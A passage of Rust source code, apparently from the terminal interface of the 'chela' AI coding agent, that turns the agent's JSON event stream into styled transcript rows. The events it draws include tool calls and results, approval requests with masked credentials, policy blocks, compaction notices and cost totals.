            };
        }
    }
    String::new()
}

/// A `tool_result` output that looks like a unified diff (has both `+` and `-`
/// content lines, ignoring `+++`/`---` headers) — AC-649-J's collapse target.
fn looks_like_diff(out: &str) -> bool {
    let (mut plus, mut minus) = (0, 0);
    for line in out.lines() {
        if line.starts_with("+++") || line.starts_with("---") {
            continue;
        }
        if line.starts_with('+') {
            plus += 1;
        } else if line.starts_with('-') {
            minus += 1;
        }
    }
    plus > 0 && minus > 0
}

fn diff_lines(out: &str) -> Vec<Logical> {
    out.lines()
        .map(|line| {
            if line.starts_with("+++") || line.starts_with("---") {
                vec![s(line.to_string(), bold())]
            } else if line.starts_with('+') {
                vec![s(line.to_string(), fg(Color::Green))]
            } else if line.starts_with('-') {
                vec![s(line.to_string(), fg(Color::Red))]
            } else {
                vec![s(line.to_string(), Style::new())]
            }
        })
        .collect()
}

/// The full action of an `approval_request`, every line numbered, for the transcript
/// (#651 T2, re-route of #820, design B). Scrollback rows wrap (`wrap::wrap`) rather
/// than truncate, so this is where the whole command can always be read; the card in
/// `main.rs` is a bounded summary that points here whenever it has to cut a line or
/// leave lines out. Written once, when the request arrives.
#[cfg(test)]
pub(crate) fn approval_transcript(tool: &str, action: &str) -> Vec<Logical> {
    approval_transcript_hidden(tool, action, 0)
}

/// `[N part(s) hidden]`: the dim marker that some credential was masked in what is shown.
pub(crate) fn hidden_note(n: usize) -> String {
    format!("[{n} part{} hidden]", if n == 1 { "" } else { "s" })
}

/// The masked copy of an approval field: the producer's `key` when it sent a string, else
/// the light scrub of `raw`, both through the light scrub. `None` when nothing changed.
fn display_copy(v: &Value, key: &str, raw: &str) -> Option<String> {
    let shown = match v.get(key) {
        Some(Value::String(x)) => crate::scrub::scrub(x),
        _ => crate::scrub::scrub(raw),
    };
    (shown != raw).then_some(shown)
}

/// [`approval_transcript`] with the hidden-parts marker on its header when `hidden > 0`.
pub(crate) fn approval_transcript_hidden(tool: &str, action: &str, hidden: usize) -> Vec<Logical> {
    let lines: Vec<&str> = action.split('\n').collect();
    let digits = lines.len().to_string().len();
    let mut out = vec![vec![
        s(
            format!("{} approval requested ", glyph("◆", "*")),
            own(fg(Color::Yellow).add_modifier(Modifier::BOLD)),
        ),
        s(
            format!(
                "{} · {} line{}",
                crate::thai_words::field_display(tool),
                lines.len(),
                if lines.len() == 1 { "" } else { "s" }
            ),
            dim(),
        ),
    ]];
    if hidden > 0 {
        out[0].push(s(format!(" {}", hidden_note(hidden)), dim()));
    }
    for (i, line) in lines.iter().enumerate() {
        out.push(vec![
            s(format!("  {:>digits$}{} ", i + 1, glyph("│", "|")), dim()),
            // Strict display form (#968 R4): an invisible or oversized cluster in the
            // action is escaped here, not only made paintable.
            s(
                crate::thai_words::action_display(line).into_owned(),
                Style::new(),
            ),
        ]);
    }
    out
}

/// AC-649-M: called once per tick from `main.rs`. `None` unless the turn has been
/// busy with no non-heartbeat event for `STALL_TIMEOUT`; shows at most once per stall.
pub fn check_stuck(live: &mut Live) -> Option<Logical> {
    if live.stuck_shown || !live.busy {
        return None;
    }
    let since = live.last_substantive?;
    if since.elapsed() < STALL_TIMEOUT {
        return None;
    }
    live.stuck_shown = true;
    Some(vec![
        s(
            format!("{} stuck ", glyph("⚠", "!")),
            fg(Color::Yellow).add_modifier(Modifier::BOLD),
        ),
        s(
            format!("no activity for {}s", STALL_TIMEOUT.as_secs()),
            dim(),
        ),
        s(
            "  — wait, ctrl+c to interrupt, or check the stderr log",
            dim(),
        ),
    ])
}

fn frame_number(id: &Value) -> Option<u64> {
    let n = id.as_str()?.strip_prefix('t')?.parse().ok()?;
    (*id == format!("t{n}")).then_some(n)
}

impl Live {
    pub fn flush_tools(&mut self) -> Vec<Logical> {
        self.tool_group
            .flush(&mut self.last_output, &mut self.last_collapsed_diff)
    }

    pub fn stop_tools(&mut self) {
        self.tool = None;
        self.tool_names.clear();
        self.tool_summary.clear();
        self.progress.clear();
    }
}

pub fn apply(line: &str, live: &mut Live, width: u16) -> Vec<Logical> {
    let v: Value = match serde_json::from_str(line) {
        Ok(v) => v,
        Err(_) => {
            // QUEUE-EXIT E7: a receipt too broken to parse still answers its line.
            if live.input_events && line.contains("\"input_received\"") {
                live.input_facts.push(InputFact::Unpaired);
            }
            let mut rows = live.flush_tools();
            rows.push(vec![s(
                format!(
                    "[non-json] {}",
                    crate::scrub::scrub(&sanitize(line.to_string()))
                ),
                notice_style(fg(Color::Red)),
            )]);
            return rows;
        }
    };
    let v = plan_request(v);
    let kind = str_of(&v, "type");
    // Still read late replies and receipts, but don't start new work for this child. A child
    // starts once, so a second start is the next recording in a replayed file.
    if live.ended
        && matches!(
            kind.as_str(),
            "turn_start" | "task_start" | "approval_request"
        )
    {
        return Vec::new();
    }
    let ungrouped =
        matches!(kind.as_str(), "tool_call" | "tool_result") || !live.tool_group.is_open();
    let thinking = kind == "thinking";
    let flush_first = matches!(
        kind.as_str(),
        "user_shell_result" | "read_file_result" | "process_start" | "approval_request"
    );
    // Keep literal output and its previews on the original wrapping path.
    let render = |live: &mut Live| {
        let literal = matches!(
            kind.as_str(),
            "message"
                | "tool_call"
                | "tool_result"
                | "command_reply"
                | "approval_request"
                | "user_shell_result"
                | "read_file_result"
        );
        let mut rows = render_event(v, kind, live, width);
        if !literal {
            for first in rows.iter_mut().filter_map(|row| row.first_mut()) {
                first.style = notice_style(first.style);
            }
        }
        rows
    };
    if ungrouped {
        return render(live);
    }
    // These events can replace the expandable output or end a session even without a row.
    let mut before = if flush_first {
        live.flush_tools()
    } else {
        Vec::new()
    };
    let rows = render(live);
    if thinking {
        return Vec::new();
    }
    if !rows.is_empty() {
        before.extend(live.flush_tools());
        before.extend(rows);
    }
    before
}

fn render_event(v: Value, kind: String, live: &mut Live, width: u16) -> Vec<Logical> {
    let input = if matches!(kind.as_str(), "input_received" | "input_taken") {
        let fact = InputFact::parse(&v);
        if fact.is_none() {
            if live.input_events && kind == "input_received" {
                live.input_facts.push(InputFact::Unpaired);
            }
            return vec![vec![s(
                format!("{} malformed {kind} event ignored", glyph("·", "-")),
                dim(),
            )]];
        }
        fact
    } else {
        None
    };
    live.events += 1;
    live.last_event = Some(Instant::now());
    let prev_kind = std::mem::replace(&mut live.last_kind, kind.clone());
    if kind != "heartbeat" {
        live.last_substantive = Some(Instant::now());
        live.stuck_shown = false;
    }
    match kind.as_str() {
        "process_start" => {
            live.ended = false;
            live.model = row_of(&v, "model");
            live.agents.clear();
            live.stop_tools();
            live.input_events = v.get("input_events").and_then(Value::as_bool) == Some(true);
            // Steers sent before this child's first event still belong to it.
            if std::mem::replace(&mut live.started, true) {
                live.steers.clear();
                live.promoted_steers.clear();
                live.compacts.clear();
                live.proposals.clear();
                (
                    live.busy,
                    live.turn_open,
                    live.took_leftovers,
                    live.input_turn,
                ) = (false, false, false, false);
            }
            live.skills = start_list(&v, "skills");
            let commands = v["commands"].as_array().into_iter().flatten();
            live.commands = commands
                .filter_map(Value::as_str)
                .filter(|name| {
                    crate::slash::COMMANDS
                        .iter()
                        .any(|(known, _)| known == name)
                        || crate::slash::may_announce(name)
                })
                .map(String::from)
                .collect();
            live.agent_defs = start_list(&v, "agents");
            live.agent_runs.clear();
            (live.runs_dropped, live.called_skill, live.sandbox_failed) = (0, None, false);
            let preset = matches!(v["sandbox"].as_str(), Some("read-only" | "workspace-write"));
            let bash = v["bash"]
                .as_str()
                .filter(|_| v["confinement_active"].is_boolean());
            live.sandboxed = match bash {
                Some("confined") => Some(true),
                Some("off" | "unconfined") => Some(false),
                _ => preset.then_some(true),
            };
            let off = bash == Some("off");
            live.sandbox_off = preset && off;
            let all = v["policy"] == "allow-all";
            live.policy_allow_all = if off {
                Some(false)
            } else {
                v["policy"].as_str().map(|_| all)
            };
            let open = bash.map_or(v["confinement_active"] != true, |b| b == "unconfined");
            live.unconfined = match (!off && all, open && v["bash_override"] == true) {
                (true, true) => {
                    "no approval and unconfined: policy allow-all, and a policy override"
                }
                (true, _) => "no approval: policy allow-all runs commands unasked",
                (_, true) => "unconfined: commands may run, by a policy override",
                _ => "",
            };
            let mut rows = vec![vec![
                s(
                    format!("{} chela ", glyph("❯", ">")),
                    fg(Color::Cyan).add_modifier(Modifier::BOLD),
                ),
                s(
                    format!(
                        "{} · {} · {}",
                        str_of(&v, "version"),
                        live.model,
                        str_of(&v, "cwd")
                    ),
                    dim(),
                ),
            ]];
            // 507-8: `start_list` reads 200 of each; a longer list says so.
            for (key, what) in [("skills", "skills"), ("agents", "agents")] {
                match v[key].as_array().map_or(0, Vec::len) {
                    n if n > START_LIST => {
                        let more = format!(
                            "  {} only the first {START_LIST} of {n} {what} are listed",
                            glyph("…", "...")
                        );
                        rows.push(vec![s(more, dim())]);
                    }
                    _ => {}
                }
            }
            rows
        }
        "turn_start" => {
            // A start has no input id. Count at most one queued steer, unless
            // chela just took the merged leftovers ahead of the queue.
            if !live.turn_open && !std::mem::take(&mut live.took_leftovers) {
                live.promoted_steers.pop_front();
            }
            // A raw `/proposals` line that opened a turn was a prompt, not a command.
            live.proposals.retain(|(id, _)| !id.is_empty());
            (live.busy, live.turn_open) = (true, true);
            live.turn = v
                .get("turn")
                .and_then(Value::as_u64)
                .unwrap_or(live.turn + 1);
            vec![]
        }
        "task_start" => {
            live.task_tools = 0;
            live.last_stop_reason.clear();
            live.plan_row.clear();
            // #609: a turn nobody typed says what started it, and is busy from here.
            match short(&v, "wake_source") {
                by if by.is_empty() => vec![],
                by => {
                    (live.busy, live.turn_open) = (true, true);
                    let by = by.replace('_', " ").replace('+', " + ");
                    notice(glyph("◇", "*"), Color::Cyan, "started by a wake", by)
                }
            }
        }
        // #609, silent on purpose: `message_delta` is a preview of the `message` that follows;
        // a `budget_charge` is bookkeeping, the plain chat prints none either; and a
        // `plan_step_status` stands between the `plan` and the `plan_progress` that draw it.
        "heartbeat"
        | "policy_evaluated"
        | "message_delta"
        | "message_delta_reset"
        | "budget_charge"
        | "plan_step_status"
        // The command_reply beside it lists the files.
        | "turn_files" => vec![],
        // #609: in place, on the strip. A chunk for any call but the one shown there (a late
        // one, after its `tool_result`) is dropped.
        "tool_progress" => {
            let (id, chunk) = (raw_of(&v, "id"), str_of(&v, "chunk"));
            let shown = live.tool_names.last().is_some_and(|(open, ..)| *open == id);
            let last = chunk.lines().rfind(|l| !l.trim().is_empty());
            if let Some(last) = last.filter(|_| shown && live.tool.is_some()) {
                // The transcript's form, not the card's: this is read, never answered.
                let last = bound_to(last.trim(), 200);
                live.progress = crate::thai_words::paint_safe(&last).into_owned();
            }
            vec![]
        }
        "subagent_progress" => {
            agent_run_update(live, &v, false);
            vec![]
        }
        "thinking" => vec![vec![s(
            format!("{} thinking …", glyph("∴", ":.")),
            fg(Color::Magenta),
        )]],
        "message" => {
            // Assistant text: default fg, no color (AC-649-G) — color carries
            // meaning elsewhere, never on the model's own words.
            vec![vec![s(str_of(&v, "text"), Style::new())], vec![]]
        }
        "tool_call" => {
            let name = str_of(&v, "name");
            let id = raw_of(&v, "id");
            let mut rows = if live.tool_group.has_call(&id) || live.tool_names.len() == TOOL_NAMES {
                live.flush_tools()
            } else {
                Vec::new()
            };
            let now = Instant::now();
            live.tool = Some((row_of(&v, "name"), now));
            live.progress.clear();
            live.task_tools += 1;
            live.tool_names.retain(|(open, ..)| *open != id);
            if live.tool_names.len() >= TOOL_NAMES {
                live.tool_names.remove(0);
            }
            let input = json_doc(v.get("input"));
            let summary = tool_summary(&name, &input);
            live.tool_summary = bound_to(&summary, 200);
            live.tool_names.push((
                id.clone(),
                name.clone(),
                Some(now),
                live.tool_summary.clone(),
            ));
            live.called_skill = (name == "skill").then(|| summary.clone());
            let group = live.grouped_tools
                && !(name == "bash" && crate::tool_rows::confinement_override(&input, false));
            let row = vec![
                s(format!("{} ", glyph("●", "*")), own(fg(Color::Green))),
                s(name, bold()),
                s(format!(" {summary}"), dim()),
            ];
            let own = if group {
                live.tool_group
                    .call(id, v["name"].as_str().unwrap_or_default(), row)
            } else {
                Some(row)
            };
            if let Some(row) = own {
                rows.extend(live.flush_tools());
                rows.push(row);
            }
            rows
        }
        "tool_result" => {
            let is_error = v.get("is_error").and_then(Value::as_bool) == Some(true);
            // The shapes below belong to one tool each; a result with no known call, or
            // from any other tool, is drawn as sent.
            let id = raw_of(&v, "id");
            let at = live.tool_names.iter().position(|(open, ..)| *open == id);
            let was_shown = at.is_some_and(|at| at + 1 == live.tool_names.len());
            let tool = at
                .map(|at| live.tool_names.remove(at).1)
                .unwrap_or_default();
            let running = live.tool_names.last().filter(|(_, _, at, _)| at.is_some());
            if was_shown && running.is_some() {
                live.progress.clear();
            }
            live.tool = running.and_then(|(_, name, at, _)| at.map(|at| (first_line(name), at)));
            live.tool_summary = running
                .map(|(_, _, _, summary)| summary.clone())
                .unwrap_or_default();
            let tool = tool.as_str();
            let doc = json_doc(v.get("output"));
            let out = str_of(&v, "output");
            let cached = crate::tool_rows::cache_hit_count(tool, &v, &doc).is_some();
            let bash = tool == "bash" && doc["stdout"].is_string();
            let stderr = if bash {
                str_of(&doc, "stderr")
            } else {
                String::new()
            };
            let diff = !bash && looks_like_diff(&out);
            let quiet = if live.tool_group.has_call(&id) {
                let bash_diff =
                    bash && (looks_like_diff(&str_of(&doc, "stdout")) || looks_like_diff(&stderr));
                crate::tool_rows::quiet_count(tool, &v, &doc, diff || bash_diff)
            } else {
                None
            };
            let mut before = if quiet.is_none() {
                live.flush_tools()
            } else {
                Vec::new()
            };
            let style = if is_error { fg(Color::Red) } else { dim() };
            // The `agent` tool answers with a JSON round report: say what it started.
            if let Some(spawned) = doc["spawned"].as_array().filter(|_| tool == "agent") {
                let plural = if spawned.len() == 1 { "" } else { "s" };
                let mut text = format!(
                    "  {}  {} helper{plural} started",
                    glyph("⎿", "L"),
                    spawned.len()
                );
                for (key, said) in [
                    ("refused", "refused"),
                    ("proposed", "proposed, not started"),
                ] {
                    match doc[key].as_array().map_or(0, Vec::len) {
                        0 => {}
                        n => text.push_str(&format!(", {n} {said}")),
                    }
                }
                before.push(vec![s(text, style)]);
                return before;
            }
            // `bash` answers with a JSON envelope: the command's own text is what is shown,
            // stdout and then stderr, through `str_of` like every other output. It never
            // takes the diff route: its rows stay indented kept output.
            let envelope = bash.then(|| {
                let part = |text: &str| {
                    if text.trim().is_empty() {
                        Vec::new()
                    } else {
                        text.lines().map(bound).collect()
                    }
                };
                let (mut rows, mut err) = (part(&str_of(&doc, "stdout")), part(&stderr));
                // The stderr rows always say so: after a `stderr:` row, or in the first row
                // when stdout printed nothing.
                let tail = err.len() + usize::from(!rows.is_empty() && !err.is_empty());
                match (rows.is_empty(), err.first_mut()) {
                    (false, Some(_)) => rows.push("stderr:".to_string()),
                    (true, Some(first)) => *first = format!("stderr: {first}"),
                    _ => {}
                }
                rows.extend(err);
                if rows.is_empty() {
                    rows.push("(no output)".to_string());
                }
                // How the command ended, when the envelope says (absent on a clean exit).
                let code = Some(cut(row_of(&doc, "returnCodeInterpretation")));
                let code =
                    code.filter(|c| !c.is_empty())
                        .map(|c| match c.strip_prefix("exit_code:") {
                            Some(n) => format!(" · exit code {n}"),
                            None => format!(" · {c}"),
                        });
                (rows, tail, code.unwrap_or_default())
            });
            if !is_error && width < 100 && diff {
                let n = out.lines().count();
                live.last_collapsed_diff = Some(diff_lines(&out));
                live.last_output = None;
                before.push(vec![s(
                    format!(
                        "  {}  diff collapsed ({n} lines) — ctrl+o to expand",
                        glyph("⎿", "L")
                    ),
                    dim(),
                )]);
            } else {
                // A failed call's text wraps by word; command output keeps its wrapping.
                let (lines, tail, code, shown_style) = match envelope {
                    Some((lines, tail, code)) => (lines, tail, code, style),
                    None => {
                        let text_style = if is_error { notice_style(style) } else { style };
                        let lines = if cached {
                            Some(vec!["answered from the cache".to_string()])
                        } else if tool == "read_files" {
                            read_files_rows(&doc)
                        } else {
                            None
                        }
                        .unwrap_or_else(|| out.lines().map(bound).collect());
                        (lines, 0, String::new(), text_style)
                    }
                };
                if let Some(n) = quiet {
                    let output = if lines.is_empty() {
                        vec![vec![s("    (no output)", shown_style)]]
                    } else {
                        lines
                            .iter()
                            .take(OUTPUT_ROWS)
                            .map(|line| vec![s(format!("    {line}"), shown_style)])
                            .collect()
                    };
                    if live
                        .tool_group
                        .complete(&id, n, output, lines.len().max(1), tail > 0)
                    {
                        before.extend(live.flush_tools());
                    }
                } else {
                    let first = lines.first().cloned().unwrap_or_default();
                    let more = keep_output(live, &lines, tail, shown_style);
                    before.push(vec![s(
                        format!("  {}  {first}{more}{code}", glyph("⎿", "L")),
                        shown_style,
                    )]);
                }
            }
            before
        }
        "policy_block" => {
            // No `tier` field exists on this event (`PolicyBlock { policy_id, reason }`
            // — confirmed against `crates/chela-transport/src/lib.rs` and every
            // `on_policy_block` call site); AC-649-L's "naming policy id and tier"
            // renders only what the wire actually carries.
            let mut spans = vec![
                s(
                    format!("{} blocked ", glyph("■", "#")),
                    own(fg(Color::Red).add_modifier(Modifier::BOLD)),
                ),
                s(
                    format!(
                        "policy {} · {}",
                        str_of(&v, "policy_id"),
                        str_of(&v, "reason")
                    ),
                    dim(),
                ),
            ];
            if prev_kind == "session_note" {
                spans.push(s("  (see kernel.log)", dim()));
            }
            vec![spans]
        }
        "session_note" => vec![vec![s(
            format!(
                "{} session note: {} ({}, errno {})",
                glyph("·", "-"),
                str_of(&v, "kind"),
                str_of(&v, "path"),
                str_of(&v, "errno"),
            ),
            dim(),
        )]],
        // chela#281 PR-281b: a REPL command's reply (the plain REPL prints it to stderr, which
        // this client never shows); the child redacts each line, and this consumer scrubs again.
        "command_reply" => {
            if v["command"] == "compact" && !live.compacts.is_empty() {
                live.compacts.remove(0); // answered in the order they were sent
                live.settle();
            }
            if v["command"] == "proposals" {
                // Answered in the order they were sent; only an approval ran like a turn.
                if live.proposals.pop_front().is_some_and(|(_, runs)| runs) {
                    live.input_turn = false;
                    live.settle();
                    // It is over: a prompt skipped later is not this command.
                    live.input_facts.push(InputFact::NoTurn("/proposals"));
                }
            }
            let lines = v["lines"].as_array().into_iter().flatten();
            let lines = lines.filter_map(|l| l.as_str());
            if v["command"] == "orchestrate" {
                lines.clone().for_each(|line| live.batch_line(line));
            }
            lines
                .map(|l| vec![s(crate::scrub::scrub(&sanitize(l.to_string())), dim())])
                .collect()
        }
        "steer_applied" | "goal_state" | "bg_state" => vec![],
        "input_received" | "input_taken" => {
            let fact = input.expect("input events were parsed above");
            if live.input_events && live.steers.is_empty() {
                live.input_facts.push(fact);
                return vec![];
            }
            if live.input_events {
                live.input_facts.push(fact.clone());
            }
            let (seq, why) = match fact {
                InputFact::Taken {
                    seq, source, kind, ..
                } if source == "steer" && kind == "turn" => {
                    if !live.input_events {
                        live.took_leftovers = !live.turn_open;
                    }
                    (seq, "the turn ended first: what it did not read of the steers runs as the next prompt")
                }
                InputFact::Received {
                    seq, disposition, ..
                } if disposition == "steer_as_prompt" => (
                    seq,
                    if live.turn_open {
                        "the turn takes no more steers: the steer runs as a prompt"
                    } else {
                        "no turn is running: the steer runs as a prompt"
                    },
                ),
                _ => return vec![],
            };
            let Some((_, id, _)) = live.steers.iter().find(|(n, ..)| *n == seq) else {
                return vec![];
            };
            if !live.input_events && !live.ended {
                if kind == "input_received" && !live.promoted_steers.contains(id) {
                    live.promoted_steers.push_back(id.clone());
                }
                live.busy = true;
            }
            vec![crate::queue::note(why.into())]
        }
        "input_ack" => {
            let answered = live
                .answered
                .take_if(|(id, _)| v["input_id"] == id.as_str());
            if str_of(&v, "status") == "rejected" {
                if live.input_events {
                    if let Some(seq) = frame_number(&v["input_id"]) {
                        live.input_facts.push(InputFact::Rejected {
                            seq,
                            not_delivered: v["reason"] == "not_delivered",
                        });
                    }
                }
                let queued = live.promoted_steers.len();
                live.promoted_steers
                    .retain(|id| v["input_id"] != id.as_str());
                if queued != live.promoted_steers.len() {
                    live.settle();
                }
                if let Some(i) = live
                    .steers
                    .iter()
                    .position(|(_, id, _)| v["input_id"] == *id)
                {
                    let (_, _, text) = live.steers.remove(i).unwrap();
                    return vec![crate::queue::note(steer_dropped(&v, &text))];
                }
                live.compacts.retain(|id| v["input_id"] != id.as_str());
                live.proposals
                    .retain(|(id, _)| v["input_id"] != id.as_str());
                live.settle(); // a refused prompt starts no turn
                if let Some((_, card)) = answered {
                    return vec![answer_refused(live, card, &str_of(&v, "reason"))];
                }
                vec![vec![s(
                    format!(
                        "{} input rejected: {}",
                        glyph("·", "-"),
                        str_of(&v, "reason")
                    ),
                    dim(),
                )]]
            } else {
                vec![]
            }
        }
        "attach_changed" => vec![vec![s(
            format!(
                "{} reattached (epoch {})",
                glyph("·", "-"),
                str_of(&v, "epoch")
            ),
            dim(),
        )]],
        "interrupt_pending" => vec![vec![s(
            format!(
                "{} interrupt pending — waiting for {} to finish",
                glyph("·", "-"),
                str_of(&v, "tool")
            ),
            dim(),
        )]],
        "approval_request" => {
            let mut lines = Vec::new();
            if let Some(stale) = live.pending_approval.take() {
                lines.push(vec![s(
                    format!(
                        "{} {} approval superseded — no answer sent{}",
                        glyph("·", "-"),
                        crate::thai_words::field_display(&stale.tool),
                        if stale.editing {
                            " (edit discarded)"
                        } else {
                            ""
                        }
                    ),
                    dim(),
                )]);
                if stale.editing {
                    live.pending_edit_interrupted = true;
                    live.interrupted_draft = stale.saved_draft;
                }
            }
            let malformed = malformed_fields(&v);
            // Raw, like the action (#1006 R1): `editable` is decided on the exact wire
            // name, and every place the tool is shown escapes it (`field_display`).
            let tool = raw_of(&v, "tool");
            // Raw (#984): the transcript and the card show the action y/a approve.
            let action = raw_of(&v, "action");
            let reason = raw_of(&v, "reason");
            // chela#1075 B21: the producer's masked copy when it sent one, else a light scrub
            // of the raw text (an older producer). The raw values stay for the answer.
            let display_action = display_copy(&v, "action_display", &action);
            let display_reason = display_copy(&v, "reason_display", &reason);
            // chela#1091: one source: the markers actually in the shown copies. chela#1148:
            // a shown copy exists only when it differs from the raw text, so it hides at
            // least one part even when it holds no complete marker (floor of 1).
            let shown_parts =
                |d: Option<&str>| d.map_or(0, |d| crate::approval::count_markers(d).max(1));
            let hidden =
                shown_parts(display_action.as_deref()) + shown_parts(display_reason.as_deref());
            lines.extend(approval_transcript_hidden(
                &tool,
                display_action.as_deref().unwrap_or(&action),
                hidden,
            ));
            if !malformed.is_empty() {
                lines.push(vec![s(
                    format!(
                        "  {} malformed approval_request (bad: {}): n/d deny only",
                        glyph("⚠", "!"),
                        malformed.join(", ")
                    ),
                    fg(Color::Red),
                )]);
            }
            let mut pending = PendingApproval::new(
                raw_of(&v, "id"),
                tool,
                action,
                raw_of(&v, "action_hash"),
                raw_of(&v, "tier"),
                raw_of(&v, "rule"),
                reason,
            );
            pending.display_action = display_action;
            pending.display_reason = display_reason;
            pending.hidden_parts = hidden;
            pending.malformed = malformed;
            pending.plan = v["plan"].as_array().map(|ids| {
                let ids = ids.iter().filter_map(Value::as_str);
                ids.map(String::from).collect()
            });
            live.pending_approval = Some(pending);
            lines
        }
        // chela#1192: chela no longer waits for this answer, so its card goes.
        "approval_cancelled" | "plan_resolved" => {
            let plan = kind == "plan_resolved";
            let id = raw_of(&v, if plan { "plan_id" } else { "id" });
            live.answered.take_if(|(_, card)| card.request_id == id);
            if let Some(gone) = live.pending_approval.take_if(|card| card.request_id == id) {
                if gone.editing {
                    live.pending_edit_interrupted = true;
                    live.interrupted_draft = gone.saved_draft;
                }
            }
            let what = if plan {
                format!("plan {}", str_of(&v, "outcome"))
            } else {
                format!("approval cancelled ({})", str_of(&v, "reason"))
            };
            vec![vec![s(format!("{} {what}", glyph("·", "-")), dim())]]
        }
        "compact" => {
            let before = v.get("before_tokens").and_then(Value::as_u64).unwrap_or(0);
            let after = v.get("after_tokens").and_then(Value::as_u64).unwrap_or(0);
            let pct = if before > 0 {
                100.0 - (after as f64 * 100.0 / before as f64)
            } else {
                0.0
            };
            vec![vec![s(
                format!(
                    "──── {} compacted {before} → {after} ({pct:.0}%) ────",
                    glyph("⟲", "~")
                ),
                own(fg(Color::Cyan)),
            )]]
        }
        // chela#844 W3-2 round 2 (I2): the manual /compact outcomes that emit no
        // `compact` event. Without this arm they were invisible here — the
        // child's stderr (where the text-mode report line goes) is redirected
        // to tui-stderr-<pid>.log and shown only when the child exits.
        "compact_notice" => {
            let code = str_of(&v, "code");
            let reason = str_of(&v, "reason");
            // chela#849 round 5 (C1): render `reason` generically for ANY code
            // that carries one, so a future code needs no new arm here.
            let base = match code.as_str() {
                "compact_noop" => "nothing to compact yet".to_string(),
                "compact_interrupted" => "interrupted — history untouched".to_string(),
                "compact_blocked" => "blocked".to_string(),
                "compact_hook_failed" => "hook failed (fail-open)".to_string(),
                // chela#864: the hook ran and said no, `fail_mode: open`
                // overrode it; and PostCompact text was injected.
                "compact_veto_overridden" => "gate said no — proceeded (fail-open)".to_string(),
                "post_compact_context_added" => "resume context added".to_string(),
                "post_compact_hook_failed" => "PostCompact hook failed".to_string(),
                "compact_transcript_unavailable" => {
                    "no transcript for the hooks (transcript_path empty)".to_string()
                }
                other => other.to_string(),
            };
            let label = if reason.is_empty() {
                base
            } else {
                format!("{base} — {reason}")
            };
            vec![vec![
                s(format!("──── {} ", glyph("⟲", "~")), own(fg(Color::Cyan))),
                s(format!("/compact: {label} ────"), fg(Color::Cyan)),
            ]]
        }
        "turn_end" => {
            // A popped prompt can finish before it emits a start (e.g. a duplicate).
            if !live.turn_open && !std::mem::take(&mut live.took_leftovers) {
                live.promoted_steers.pop_front();
            }
            (live.turn_open, live.answered, live.input_turn) = (false, None, false);
            if live.input_events {
                live.input_facts.push(InputFact::TurnBoundary);
            }
            live.settle();
            live.tool = None;
            // Keep the names for late results, but do not show these calls as running.
            live.tool_names
                .iter_mut()
                .for_each(|(_, _, at, _)| *at = None);
            match v.get("cost_usd").and_then(Value::as_f64) {
                Some(c) => {
                    let priced = priced_calls(&v, c);
                    live.cost += c;
                    for counted in [&mut live.task_counted, &mut live.process_counted] {
                        *counted = (counted.0 + c, counted.1 + priced);
                    }
                    live.cost_priced |= priced > 0;
                }
                // chela#871: a turn that made calls but logged no cost is unknown spend.
                None if v["usage"]["calls"].as_u64().unwrap_or(0) > 0 => live.cost_partial = true,
                None => {}
            }
            live.cost_partial |= usage_partial(&v);
            let reason = str_of(&v, "stop_reason");
            live.last_stop_reason = reason.clone();
            if reason == "duplicate_skipped" {
                if live.skip_duplicate_notice {
                    return vec![];
                }
                return vec![vec![s(
                    format!("  {} {}", glyph("↳", "->"), DUPLICATE_NOTICE),
                    notice_style(fg(Color::Yellow)),
                )]];
            }
            let (gl, color) = match reason.as_str() {
                "done" | "assistant_stopped" => (glyph("✓", "OK"), Color::Green),
                "context_exhausted" | "interrupted" => (glyph("▲", "!"), Color::Yellow),
                _ => (glyph("✗", "X"), Color::Red),
            };
            let style = fg(color).add_modifier(Modifier::BOLD);
            vec![vec![
                s(format!("{gl} "), own(style)),
                s(reason, style),
                s(
                    format!("  · turn {} · session {}", live.turn, live.session_cost()),
                    dim(),
                ),
            ]]
        }
        // chela#871 R2: a usage-less call (a summariser side call too) is unknown spend.
        "provider_usage" => {
            live.cost_partial |= v["usage_missing"].as_bool().unwrap_or(false);
            vec![]
        }
        // #454: a sub-agent request that was not started as asked says why; a plain start
        // is shown by `subagent_start`.
        "spawn_decision" => match row_of(&v, "downgraded_to").as_str() {
            "" | "none" => vec![],
            to => vec![vec![s(
                format!("  agent request → {to}: {}", row_of(&v, "reason")),
                dim(),
            )]],
        },
        "subagent_start" => {
            let kind = row_of(&v, "subagent_type");
            live.agents.insert(str_of(&v, "call_id"), kind.clone());
            let id = run_id(str_of(&v, "call_id"));
            let repeat = live.agent_runs.iter().any(|r| r.running && r.call_id == id);
            live.agent_runs.extend((!repeat).then(|| AgentRun {
                call_id: id,
                kind: cut(kind.clone()),
                model: cut(row_of(&v, "model")),
                state: "running".into(),
                running: true,
                since: Some(Instant::now()),
                ..Default::default()
            }));
            let over = live.agent_runs.len().saturating_sub(200);
            live.agent_runs.drain(..over); // bounded, whatever the stream sends
            let mut rows = vec![vec![s(
                format!(
                    "  {} agent {kind} started · {}",
                    glyph("▸", ">"),
                    row_of(&v, "model")
                ),
                dim(),
            )]];
            // 514-9: the panel lists 200 runs; the first cut says so, then every 100th.
            let before = live.runs_dropped;
            live.runs_dropped += over;
            if over > 0 && (before == 0 || before / 100 != live.runs_dropped / 100) {
                let n = live.runs_dropped;
                let said = format!(
                    "  {} the panel lists 200 agents: {n} older not shown",
                    glyph("…", "...")
                );
                rows.push(vec![s(said, dim())]);
            }
            rows
        }
        "subagent_end" => {
            agent_run_update(live, &v, true);
            let kind = live.agents.remove(&str_of(&v, "call_id"));
            let kind = kind.unwrap_or_else(|| "agent".to_string());
            let status = row_of(&v, "status");
            let secs = sane(&v, "duration_secs").map_or(String::new(), |d| format!(" · {d:.0}s"));
            let cost = sane(&v, "cost_usd").map_or(String::new(), |c| {
                format!(" · {}", cost_label(Some(c), false))
            });
            let style = if status == "ok" {
                dim()
            } else {
                fg(Color::Red)
            };
            let reason = agent_end_reason(&v, &status);
            let mut row = format!("  {} agent {kind} {status}{secs}{cost}", glyph("◂", "<"));
            if !reason.is_empty() {
                row.push_str(&format!(" {} {reason}", glyph("·", "-")));
                row = crate::take_graphemes(&row, usize::from(width));
            }
            vec![vec![s(row, style)]]
        }
        "model_switch" => {
            // An empty `to` names no model: the footer keeps the one it has.
            let to = row_of(&v, "to");
            if !to.is_empty() {
                live.model.clone_from(&to);
            }
            let named = |m: String| {
                if m.is_empty() {
                    "(none named)".to_string()
                } else {
                    m
                }
            };
            let from = named(row_of(&v, "from"));
            vec![vec![s(format!("  model {from} → {}", named(to)), dim())]]
        }
